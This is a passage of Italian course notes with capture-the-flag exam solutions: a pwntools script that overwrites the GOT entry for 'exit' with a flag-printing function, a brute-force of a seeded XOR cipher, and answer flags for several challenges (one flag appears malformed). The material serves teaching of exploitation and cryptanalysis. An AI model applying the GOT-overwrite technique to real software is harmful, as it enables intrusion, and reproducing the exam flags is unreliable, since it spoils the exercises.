1) What about giving him a "partner"? \[Y\]/n

2) What do you want to write?

3) Where do you want to write?

Per il primo input basterà inserire y.

Si può trovare la funzione *give\_the\_man\_a\_cat* che stampa la flag.

![Image on page 272, not described yet](images/a31fc67b8dcf.webp)

La funzione *give\_the\_man\_a\_cat* sarà il nostro where.

Analizzando con IDA per trovare il Where (GOT) da sostituire con la funzione give\_the\_man\_a\_cat troviamo "exit" l'ultima funzione che viene eseguita dal programma, che sarà il nostro What.

Lo script pwntools è come segue: *from pwn import \** *context.binary = "./vuln"* *p = process()* *p.sendline(b"y")* *p.sendline(str(context.binary.functions\["give\_the\_man\_a\_cat"\].address).encode("ascii"))* *p.sendline(str(context.binary.got\["exit"\]).encode("ascii"))* *p.interactive()*

L’immagine riporta la flag:

![Image on page 272, not described yet](images/6ef7e1333b53.webp)

Exam 21-09-2022

1) BB: Testo e Soluzione

*We retrieved an important message.*

*However, we cannot understand the language used ...* *can you help us?*

*We know the attacker generated a random key with keygen, and then he used* *the mixer function to encrypt it.*

*The flag is in spritzCTF{} format.*

Il messaggio all’interno di *message.txt* è come segue: kkAAAAAAAAAAAAAAAAAAAAAAAA"5' \> (e così via)

Forniscono un codice all’interno di *student.py*: *import numpy as np* *def keygen():* *key = np.random.randint(size = 1, low = 0, high =100000000)\[0\]* *return key* *def mixer(message, key):* *np.random.seed(key)* *code = np.random.randint(size = 1, low = 50, high =100)\[0\]*

```
    return ''.join([chr(ord(x) ^ code) for x in message])
```

*with open("message.txt", "r") as file:* *cipher = file.read()*

Soluzione

Facendo una crittoanalisi del codice:

- abbiamo una funzione *keygen()* che genera una chiave casuale di ordine 1 tra 0 e un numero molto grande; serve per creare un numero gigantesco ma aumenta solo la complessità del file
- abbiamo una funzione *mixer()* che pianta un seme casuale e nuovamente esegue uno XOR tra messaggio e numero casuale

Tentando un approccio bruteforce banale,

![Image on page 273, not described yet](images/088d4477d613.webp)

come tra l’altro già visto in altro esercizio, si ottiene la flag in una delle iterazioni. Per esempio, provando con: *for k in range(5000):* *decoded= mixer(cipher, k)* *if "spritzCTF" in decoded:* *print(decoded)*

```
La flag è: spritzCTF{breaking_bad}
```

2) Student

Si faccia riferimento al testo e alla soluzione che contiene la flag: *\`SPRITZCTF={webgame2020\_03}\`*

3) Sumiti

Si faccia riferimento al testo e alla soluzione con flag*:*

```
SPRITZ{TwO_EuRo_PleAs3}
```

4) GOT Sucks

Si faccia riferimento al testo e alla soluzione con flag*:*

```
SPRITZ{GoT_Hijacking_iS_FUn{flag}
```
